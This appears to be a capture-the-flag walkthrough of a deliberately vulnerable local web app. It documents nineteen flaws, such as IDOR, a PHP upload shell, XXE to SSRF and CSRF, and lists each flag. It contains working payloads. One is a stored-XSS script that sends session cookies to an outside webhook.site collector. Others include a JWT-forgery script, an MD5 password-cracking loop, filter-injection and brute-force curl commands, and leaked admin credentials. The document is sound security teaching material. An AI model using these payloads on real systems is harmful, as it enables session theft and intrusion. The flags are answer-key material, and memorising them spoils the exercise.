# Darkly — Complete Web Security Audit (Walk-through)

Combined write-up of the audit. Each entry below jumps to its section.

## Table of Contents

  - [Reconnaissance](#reconnaissance)
  - [First vulnerability -- BAC (Broken Access Control)](#first-vulnerability----bac-broken-access-control)
  - [Second vulnerability -- File Upload via Account Takeover (Student account)](#second-vulnerability----file-upload-via-account-takeover-student-account)
  - [Third vulnerability -- Stored XSS (Cross Site Scripting)](#third-vulnerability----stored-xss-cross-site-scripting)
  - [Fourth vulnerability -- Insecure Password Reset](#fourth-vulnerability----insecure-password-reset)
  - [Fifth vulnerability -- hidden api endpoint](#fifth-vulnerability----hidden-api-endpoint)
  - [Sixth vulnerability -- Mass Assignment](#sixth-vulnerability----mass-assignment)
  - [Seventh vulnerability -- XXE leading to SSRF](#seventh-vulnerability----xxe-leading-to-ssrf)
  - [Eighth vulnerability -- Privilege Escalation via PocketBase](#eighth-vulnerability----privilege-escalation-via-pocketbase)
  - [Ninth vulnerability -- Local File Inclusion (LFI)](#ninth-vulnerability----local-file-inclusion-lfi)
  - [Tenth vulnerability -- CSRF (Cross-Site Request Forgery)](#tenth-vulnerability----csrf-cross-site-request-forgery)
- [Bonus part — additional vulnerabilities (no flag required)](#bonus-part--additional-vulnerabilities-no-flag-required)
  - [Eleventh vulnerability -- Reflected XSS (Newsletter)](#eleventh-vulnerability----reflected-xss-newsletter)
  - [Twelfth vulnerability -- Open Redirect](#twelfth-vulnerability----open-redirect)
  - [Thirteenth vulnerability -- Weak & leaked JWT signing secret → session forgery](#thirteenth-vulnerability----weak--leaked-jwt-signing-secret--session-forgery)
  - [Fourteenth vulnerability -- Weak passwords + exposed MD5 password hints (Cryptographic / Auth failure)](#fourteenth-vulnerability----weak-passwords--exposed-md5-password-hints-cryptographic--auth-failure)
  - [Fifteenth vulnerability -- PocketBase filter injection (NoSQL-style injection)](#fifteenth-vulnerability----pocketbase-filter-injection-nosql-style-injection)
  - [Sixteenth vulnerability -- Sensitive data / schema disclosure & BOLA](#sixteenth-vulnerability----sensitive-data--schema-disclosure--bola)
  - [Seventeenth vulnerability -- Security misconfiguration (verbose headers, non-HttpOnly cookie, exposed admin console)](#seventeenth-vulnerability----security-misconfiguration-verbose-headers-non-httponly-cookie-exposed-admin-console)
  - [Eighteenth vulnerability -- Vulnerable & Outdated Components (OWASP A06)](#eighteenth-vulnerability----vulnerable--outdated-components-owasp-a06)
  - [Nineteenth vulnerability -- Security Logging & Monitoring Failures (OWASP A09)](#nineteenth-vulnerability----security-logging--monitoring-failures-owasp-a09)
- [Summary](#summary)

---
## Reconnaissance

The application is reachable at `http://localhost:4942`. The unauthenticated
session is a guest. Visible surfaces include sign-in, forum, and agenda.

<p align="center">
  <img src="images/general/interaction.png" alt="App Screenshot" width="800">
</p>

`robots.txt` lists several disallowed endpoints.

<p align="center">
  <img src="images/general/recon1.png" alt="App Screenshot" width="800">
</p>

The forum also exposes student and staff content to a guest.

## First vulnerability -- BAC (Broken Access Control)

> ### [Read the full breach write-up — exploit, impact & remediation →](01-broken-access-control-idor/explanation.md)

A forum post titled “scheduled maintenance” contains a **View profile** link.
As a guest, that link opens another user’s internal profile and returns the
first flag:

```text
Flag: FLAG{1d0r_ur_pr0f1l3_1s_m1n3}
```

<p align="center">
  <img src="01-broken-access-control-idor/Resources/idor3.png" alt="App Screenshot" width="800">
</p>

The profile includes a private note labelled “Only visible to wil”. The server
serves the object to an unauthenticated requester.

## Second vulnerability -- File Upload via Account Takeover (Student account)

> ### [Read the full breach write-up — exploit, impact & remediation →](02-unrestricted-file-upload/explanation.md)

A student post on `/forum` describes a password-reset issue. The IDOR from
breach 01 exposes that student’s email. The reset flow accepts a request for
that email and allows the password to be changed from the reset page, without
proof that the requester controls the mailbox.

After login as the student, `/profile` exposes an avatar upload. The server
does not validate MIME type, extension, or file content. A PHP payload is
accepted:

```text
cat << 'EOF' > payload.php
<?php echo system('id'); ?>
EOF
```

Uploading the file executes it and returns the flag:

<p align="center">
  <img src="02-unrestricted-file-upload/Resources/ato11.png" alt="App Screenshot" width="700">
</p>

```text
Flag: FLAG{unr3str1ct3d_upl0ad_g0_brrr}
```

The payload only runs `id` to prove code execution. It is not a reverse shell.

## Third vulnerability -- Stored XSS (Cross Site Scripting)

> ### [Read the full breach write-up — exploit, impact & remediation →](03-stored-xss/explanation.md)

The forum allows a new post with a title and content. A hint states:

```text
🛡️ Every new post is opened by our automated moderation bot for review, usually within a minute.
```

User-controlled forum content is stored and later rendered in the bot’s
browser. A cookie-stealing script is posted, with a collector on `webhook.site`:

```text
<script>
var webhookUrl = "2874514b-18c5-48eb-91bb-c0371cb9b98c"; 
var victimCookies = document.cookie;
fetch(webhookUrl + "?c=" + encodeURIComponent(victimCookies));
</script>
```

The bot renders the post, the collector receives its cookies, and the flag is
recovered:

<p align="center">
  <img src="03-stored-xss/Resources/sxss5.png" alt="App Screenshot" width="700">
</p>

```text
Flag: FLAG{xss_st0r3d_1s_n0t_4_f34tur3_w1l}
```

## Fourth vulnerability -- Insecure Password Reset

> ### [Read the full breach write-up — exploit, impact & remediation →](04-insecure-password-reset/explanation.md)

On `/forum`, a student named `benjamin` posted a public PSA: the reset link
worked with no email, the token was in the URL, and the token is `md5(email)`.
The same post states that the account recovery code is on the profile settings
page.

`benjamin`’s email is public from breach 01. A reset is requested for that
account. The token in the reset URL equals `md5(benjamin's email)`. A new
password is set with the forged token, and the session is then `benjamin`.

`/profile/me/settings` contains a field labelled “Account recovery code”, which
is the flag:

<p align="center">
  <img src="04-insecure-password-reset/Resources/forpass7.png" alt="App Screenshot" width="600">
</p>

```text
Flag: FLAG{r3s3t_t0k3n_w4s_just_md5_lol}
```

## Fifth vulnerability -- hidden api endpoint

> ### [Read the full breach write-up — exploit, impact & remediation →](05-hidden-api-endpoint/explanation.md)

`robots.txt` lists disallowed endpoints. Several return 403, redirects, or
404. `/api/grades` is public and returns data, including the flag, to an
unauthenticated client:

<p align="center">
  <img src="05-hidden-api-endpoint/Resources/api2.png" alt="App Screenshot" width="700">
</p>

```text
Flag: FLAG{md5_1s_4_n4m3pl4t3_n0t_4_l0ck}
```

## Sixth vulnerability -- Mass Assignment

> ### [Read the full breach write-up — exploit, impact & remediation →](06-mass-assignment/explanation.md)

A student session has limited privileges. The next role is campus staff.
`/staff` indicates that `PATCH /api/profile` can be used.

Burp Repeater is used to change the path to `/api/profile`, switch the method
to `PATCH`, and send a body that sets the role:

<p align="center">
  <img src="06-mass-assignment/Resources/ma7.png" alt="App Screenshot" width="800">
</p>

The server returns 200 OK. The session is now campus staff. The staff
dashboard contains the flag:

<p align="center">
  <img src="06-mass-assignment/Resources/ma10.png" alt="App Screenshot" width="800">
</p>

```text
Flag: FLAG{just_p4tch_y0ur_0wn_r0l3_lol}
```

## Seventh vulnerability -- XXE leading to SSRF

> ### [Read the full breach write-up — exploit, impact & remediation →](07-xxe-to-ssrf/explanation.md)

A hint on `/staff/dashboard` points to server-side request forgery. The same
dashboard links to PocketBase on `localhost:8090`. `/internal/config` returns
403 when requested directly.

The agenda accepts XML. An external entity is defined to fetch the internal
endpoint:

```xml
<?xml version="1.0"?>
<!DOCTYPE agenda [
  <!ENTITY xxe SYSTEM "http://127.0.0.1:4942/internal/config">
]>
<agenda>
  <event>
    <title>&xxe;</title>
    <date>2042-01-15</date>
  </event>
</agenda>
```

The uploaded document is parsed server-side and the internal config is
returned:

<p align="center">
  <img src="07-xxe-to-ssrf/Resources/xxetossrf6.png" alt="App Screenshot" width="800">
</p>

```json
{"jwt_secret":"42network","pb_admin_email":"admin@42network.local",
"pb_admin_password":"Darkly42Admin!","app_version":"1.0.0",
"campus":"wilcity","darkly_flag":"FLAG{d3fus3dxml_n3xt_spr1nt_pr0m1s3}"}
```

```text
Flag: FLAG{d3fus3dxml_n3xt_spr1nt_pr0m1s3}
```

The same response leaks PocketBase admin credentials:

```json
"pb_admin_email":"admin@42network.local",
"pb_admin_password":"Darkly42Admin!"
```

## Eighth vulnerability -- Privilege Escalation via PocketBase

> ### [Read the full breach write-up — exploit, impact & remediation →](08-privilege-escalation-pocketbase/explanation.md)

The leaked credentials grant admin access to PocketBase. The admin console
exposes every user and collection, and records can be edited, including roles.

The `internal_audit` collection contains the flag:

<p align="center">
  <img src="08-privilege-escalation-pocketbase/Resources/pea6.png" alt="App Screenshot" width="800">
</p>

```text
Flag: FLAG{th3_und3rsc0r3_sl4sh_kn0ws_th3_w4y}
```

## Ninth vulnerability -- Local File Inclusion (LFI)

> ### [Read the full breach write-up — exploit, impact & remediation →](09-lfi-path-traversal/explanation.md)

The `/project` page source mentions `/projects/download` and `faq_darkly.pdf`.
`/etc/passwd` returns 403, and a naive traversal returns 404. The `/backup`
response headers disclose the backup layout:

```text
x-backup-schedule: daily@03:00
x-backup-dest: localhost:/opt/pocketbase/pb_data
x-backup-exclude: data/private_notes.txt
x-last-backup: 2024-12-01T03:00:00Z
```

The excluded file is `private_notes.txt`. A first traversal attempt is
forbidden. Adjusting the traversal depth resolves the file and returns the
flag:

<p align="center">
  <img src="09-lfi-path-traversal/Resources/lfi8.png" alt="App Screenshot" width="800">
</p>

```text
Flag: FLAG{d0t_d0t_sl4sh_4ll_th3_w4y_d0wn}
```

## Tenth vulnerability -- CSRF (Cross-Site Request Forgery)

> ### [Read the full breach write-up — exploit, impact & remediation →](10-csrf-origin-validation/explanation.md)

Hints point to CSRF, a `SameSite=Lax` cookie, and `POST /profile/me/settings`.

After login as `jdoe`, the session cookie attributes are:

```text
set-cookie: session=eyJhbGciOiJIUzI1NiIs...; Path=/; SameSite=lax
```

The cookie has no `Secure` or `HttpOnly` flag, and `SameSite=lax`. Converting
the state-changing request to `GET /profile/me/settings?first_name=x&...` does
not apply the update: GET only renders the page.

`POST /profile/me/settings` updates `first_name`, `last_name`, and `campus`.
The request is replayed in Repeater with a forged `Origin` header:

<p align="center">
  <img src="10-csrf-origin-validation/Resources/csrf_origin2.png" alt="App Screenshot" width="900">
</p>

```text
POST /profile/me/settings HTTP/1.1
Origin: https://example.com
Cookie: session=<jdoe's session>
...

first_name=CSRF_ORIGIN_TEST&last_name=Doe&campus=Wilcity
```

The server returns 302 to the settings page. The flag is in the redirect:

```text
location: /profile/me/settings?csrf_flag=FLAG%7Bcsrf_4ny_0r1g1n_1s_w3lc0m3%7D
```

```text
Flag: FLAG{csrf_4ny_0r1g1n_1s_w3lc0m3}
```

The endpoint has no `Origin`/`Referer` check and no CSRF token. The only
control in front of it is the browser’s `SameSite=Lax` cookie policy.

A cross-origin auto-submitting HTML `<form method="POST">` was also tested in
Chromium with the victim session already set. The browser withheld the
`session` cookie on that cross-site POST, and the request was redirected to
`/login`. The naive hosted-form version of the attack does not work against a
current browser.

The remaining risk is any request that reaches the endpoint with the cookie
attached and a forged origin: a same-site attacker-controlled subdomain, an
older or non-compliant browser or webview, a proxy or extension that replays
captured requests, or a direct HTTP client. The application does not check
`Origin`.

---

# Bonus part — additional vulnerabilities (no flag required)

## Eleventh vulnerability -- Reflected XSS (Newsletter)

> ### [Read the full breach write-up — exploit, impact & remediation →](11-reflected-xss/explanation.md)

The `/newsletter` page echoes the `email` parameter unescaped into the
“subscribed with:” success banner. HTML comments on the page discuss the
missing escaping:

```html
<!-- wil: the "subscribed with: ___" banner echoes your email straight back. sophie: unescaped?? wil: define "unescaped". -->
<!-- emilie: someone subscribed with a <script> tag last week. wil: bold of them. it worked. -->
```

The subscribe form `POST`s to `/newsletter`, which 302-redirects to
`/newsletter?email=<input>&msg=subscribed`. The banner is rendered from that
query string. The `<input value="...">` attribute is HTML-escaped. The banner
`<div>` is not.

Exploit, opened in a browser while logged in:

```text
http://localhost:4942/newsletter?email=<script>alert(document.cookie)</script>&msg=subscribed
```

The script executes and displays the session cookie.

## Twelfth vulnerability -- Open Redirect

> ### [Read the full breach write-up — exploit, impact & remediation →](12-open-redirect/explanation.md)

The footer “42.tech” / “Intra” links go through a redirector that trusts an
attacker-controlled URL:

```bash
curl -s -D - "http://localhost:4942/redirect?next=https://evil.example.com"
# HTTP/1.1 307 Temporary Redirect
# location: https://evil.example.com
```

`next` is followed to any external host. Protocol-relative `//evil.com` also
works. Only the `next` parameter is honoured.

## Thirteenth vulnerability -- Weak & leaked JWT signing secret → session forgery

> ### [Read the full breach write-up — exploit, impact & remediation →](13-jwt-weak-secret-forgery/explanation.md)

The application signs its session cookie with HS256 using the secret
`42network`. The secret is guessable and leaked twice: base64 in Wil’s
maintenance forum post (`dmFsaWRhdGlvbl9rZXk9NDJuZXR3b3Jr` →
`validation_key=42network`) and in the XXE-leaked `/internal/config`
(`jwt_secret`).

The real cookie verifies against that secret. A forged session can impersonate
another user:

```python
import hmac, hashlib, base64, json
b = lambda x: base64.urlsafe_b64encode(x).rstrip(b'=').decode()
h = b(b'{"alg":"HS256","typ":"JWT"}')
# impersonate wil (a staff user) by his PocketBase id in the `sub` claim
p = b(json.dumps({"sub":"k1asdfeditojrb4","login":"wil","role":"god","exp":2000000000},
                 separators=(',',':')).encode())
sig = b(hmac.new(b"42network", f"{h}.{p}".encode(), hashlib.sha256).digest())
print(f"session={h}.{p}.{sig}")
```

The server validates the HS256 signature. An `alg:none`, wrong-key, or
unsigned token is rejected (302 → `/login`). The effective role is read from
the database record identified by `sub`. The `role` claim in the token is
ignored. The exploit forges a validly signed token for any `sub`. Impersonating
`sub=k1asdfeditojrb4` (wil, staff) or `sub=enplwhu8jfo56oi` (sophie, god)
returns 200 on `/admin` and `/staff/dashboard`.

## Fourteenth vulnerability -- Weak passwords + exposed MD5 password hints (Cryptographic / Auth failure)

> ### [Read the full breach write-up — exploit, impact & remediation →](14-weak-passwords-md5-hints/explanation.md)

Every user record carries a `pw_hint` field that is the unsalted MD5 of the
password. The field is readable through the IDOR / PocketBase exposure.
Cracking against `rockyou.txt`:

```python
import hashlib
hints = {"jdoe":"e99a18c428cb38d5f260853678922e03",
         "benjamin":"d7b3e05e072dbee908fdc39db9ab16d7"}
rev = {v:k for k,v in hints.items()}
for w in open("rockyou.txt","rb"):
    w = w.rstrip(b"\r\n")
    h = hashlib.md5(w).hexdigest()
    if h in rev: print(rev[h], "=>", w.decode("latin-1"))
# jdoe => abc123
# benjamin => b3njamin!
```

`benjamin:b3njamin!` is accepted by PocketBase
(`/api/collections/users/auth-with-password`), which confirms that the hint
matches the real password.

## Fifteenth vulnerability -- PocketBase filter injection (NoSQL-style injection)

> ### [Read the full breach write-up — exploit, impact & remediation →](15-pocketbase-filter-injection/explanation.md)

`/api/grades?student=<id>` builds a PocketBase filter string from the parameter
without sanitisation. Filter syntax can be injected. The forum `search`
parameter is injectable the same way.

```bash
# normal: one student's grades
curl -s "http://localhost:4942/api/grades?student=z4p1cnx47mfy50f"

# injection: dump ALL grades regardless of student
curl -s --get "http://localhost:4942/api/grades" --data-urlencode 'student=x" || "1"="1'

# forum search returns every post when the filter is broken out of
curl -s --get "http://localhost:4942/forum" --data-urlencode 'search=zzz" || "1"="1'   # 13/13 posts
```

`/api/docs-internal` documents the sink:
`"flag field accessible via GET /api/grades?student={id}"`.

## Sixteenth vulnerability -- Sensitive data / schema disclosure & BOLA

> ### [Read the full breach write-up — exploit, impact & remediation →](16-sensitive-data-disclosure-bola/explanation.md)

Several endpoints leak information that should stay internal:

```bash
# 1) Internal API schema: writable fields, role enum, and the injection hint
curl -s "http://localhost:4942/api/docs-internal"

# 2) BOLA: the single-user endpoint returns private fields for ANY id
curl -s -H "Cookie: session=<any valid session>" \
     "http://localhost:4942/api/users/<victim_id>"     # exposes private_note, pw_hint, recovery_code

# 3) XXE-reachable localhost config (see vuln #7) leaks jwt_secret + PB admin creds
```

`/api/docs-internal` exposes the mass-assignment field list and the grades
injection point. `/api/users/{id}` returns private fields for any id.

## Seventeenth vulnerability -- Security misconfiguration (verbose headers, non-HttpOnly cookie, exposed admin console)

> ### [Read the full breach write-up — exploit, impact & remediation →](17-security-misconfiguration/explanation.md)

Several hardening failures weaken the platform:

```bash
curl -s -D - -o /dev/null "http://localhost:4942/"
# x-powered-by: Python/3.11 FastAPI/0.104     <- stack/version disclosure
# x-pocketbase: http://localhost:8090          <- points straight at the backend
# x-42-internal: campus=paris                  <- internal metadata
curl -s -D - -o /dev/null "http://localhost:4942/backup"
# x-backup-dest: localhost:/opt/pocketbase/pb_data
# x-backup-exclude: data/private_notes.txt     <- the LFI target for flag #9
```

Additional items:
- The session cookie is not `HttpOnly`. `document.cookie` returns the JWT
  (shown in vuln #11), so XSS can steal the session.
- The PocketBase admin UI is reachable at `http://localhost:8090/_/`. Combined
  with the leaked admin credentials (vuln #7 → #8), this gives full database
  control.
- Framework and version banners disclose the stack.

## Eighteenth vulnerability -- Vulnerable & Outdated Components (OWASP A06)

> ### [Read the full breach write-up — exploit, impact & remediation →](18-outdated-components/explanation.md)

The stack advertises exact versions. A deploy log states that a security
library was disabled:

```bash
curl -s -D - http://localhost:4942/ | grep -i "server\|x-powered"
# server: uvicorn/0.24.0 Linux
# x-powered-by: Python/3.11 FastAPI/0.104     <- old FastAPI
# (PocketBase 0.22.4, from /api/settings)
```

```text
# DEPLOY LOG (HTML comment, every page)
v1.3.4 — wil — "disabled defusedxml temporarily" (that was 6 months ago)
v1.3.7 — emilie reported: replace stdlib xml.etree with defusedxml
```

Running stdlib `xml.etree` instead of `defusedxml` is the component condition
that makes the XXE (vuln #7) possible. FastAPI `0.104`, uvicorn `0.24.0`, and
PocketBase `0.22.4` are outdated releases with published advisories.

- No flag.

## Nineteenth vulnerability -- Security Logging & Monitoring Failures (OWASP A09)

> ### [Read the full breach write-up — exploit, impact & remediation →](19-logging-monitoring-failures/explanation.md)

There is no meaningful logging, alerting, or anti-automation. The telemetry
endpoint stores nothing useful:

```bash
# 6 wrong logins in a row — no lockout, no captcha, no throttling
for i in 1 2 3 4 5 6; do
  curl -s -o /dev/null -w "%{http_code}\n" http://localhost:4942/login \
       -X POST --data-urlencode username=jdoe --data-urlencode password=wrong$i
done      # -> 302, 302, 302, 302, 302, 302

# telemetry accepts anything and stores nothing useful
curl -s http://localhost:4942/api/telemetry/heartbeat -X POST \
     -H 'Content-Type: application/json' -d '{"ts":0,"page":"x","ua":"x"}'
# {"status":"ok","ts":...}
```

```text
# DEPLOY LOG
v1.3.6 — wil — "added telemetry" (it's just a console.log)
```

During the audit, requests covering credential guessing, session forgery, XSS
against the moderation bot, and database dumps were not rate-limited or
blocked. The PocketBase request log (`/api/logs`) is readable once the admin
console is reached.

- No flag.

---

# Summary

| # | Vulnerability | Flag |
|---|---|---|
| [1](#first-vulnerability----bac-broken-access-control) | Broken Access Control / IDOR | `FLAG{1d0r_ur_pr0f1l3_1s_m1n3}` |
| [2](#second-vulnerability----file-upload-via-account-takeover-student-account) | Unrestricted File Upload | `FLAG{unr3str1ct3d_upl0ad_g0_brrr}` |
| [3](#third-vulnerability----stored-xss-cross-site-scripting) | Stored XSS (moderation bot) | `FLAG{xss_st0r3d_1s_n0t_4_f34tur3_w1l}` |
| [4](#fourth-vulnerability----insecure-password-reset) | Insecure Password Reset (md5 token) | `FLAG{r3s3t_t0k3n_w4s_just_md5_lol}` |
| [5](#fifth-vulnerability----hidden-api-endpoint) | Hidden API / BOLA (`/api/grades`) | `FLAG{md5_1s_4_n4m3pl4t3_n0t_4_l0ck}` |
| [6](#sixth-vulnerability----mass-assignment) | Mass Assignment (role → cadet) | `FLAG{just_p4tch_y0ur_0wn_r0l3_lol}` |
| [7](#seventh-vulnerability----xxe-leading-to-ssrf) | XXE → SSRF (`/internal/config`) | `FLAG{d3fus3dxml_n3xt_spr1nt_pr0m1s3}` |
| [8](#eighth-vulnerability----privilege-escalation-via-pocketbase) | Privilege Escalation via PocketBase | `FLAG{th3_und3rsc0r3_sl4sh_kn0ws_th3_w4y}` |
| [9](#ninth-vulnerability----local-file-inclusion-lfi) | LFI / Path Traversal | `FLAG{d0t_d0t_sl4sh_4ll_th3_w4y_d0wn}` |
| [10](#tenth-vulnerability----csrf-cross-site-request-forgery) | CSRF — no Origin/Referer validation (`/profile/me/settings`) | `FLAG{csrf_4ny_0r1g1n_1s_w3lc0m3}` |
| [11](#eleventh-vulnerability----reflected-xss-newsletter) | Reflected XSS (Newsletter) | — (no flag) |
| [12](#twelfth-vulnerability----open-redirect) | Open Redirect | — (no flag) |
| [13](#thirteenth-vulnerability----weak--leaked-jwt-signing-secret--session-forgery) | Weak/leaked JWT secret → session forgery | — (no flag) |
| [14](#fourteenth-vulnerability----weak-passwords--exposed-md5-password-hints-cryptographic--auth-failure) | Weak passwords + exposed MD5 pw_hint | — (no flag) |
| [15](#fifteenth-vulnerability----pocketbase-filter-injection-nosql-style-injection) | PocketBase filter injection | — (no flag) |
| [16](#sixteenth-vulnerability----sensitive-data--schema-disclosure--bola) | Sensitive data / schema disclosure & BOLA | — (no flag) |
| [17](#seventeenth-vulnerability----security-misconfiguration-verbose-headers-non-httponly-cookie-exposed-admin-console) | Security misconfiguration (headers / cookie / admin console) | — (no flag) |
| [18](#eighteenth-vulnerability----vulnerable--outdated-components-owasp-a06) | Vulnerable & outdated components (A06 — defusedxml disabled) | — (no flag) |
| [19](#nineteenth-vulnerability----security-logging--monitoring-failures-owasp-a09) | Security logging & monitoring failures (A09 — fake telemetry, no rate-limit) | — (no flag) |
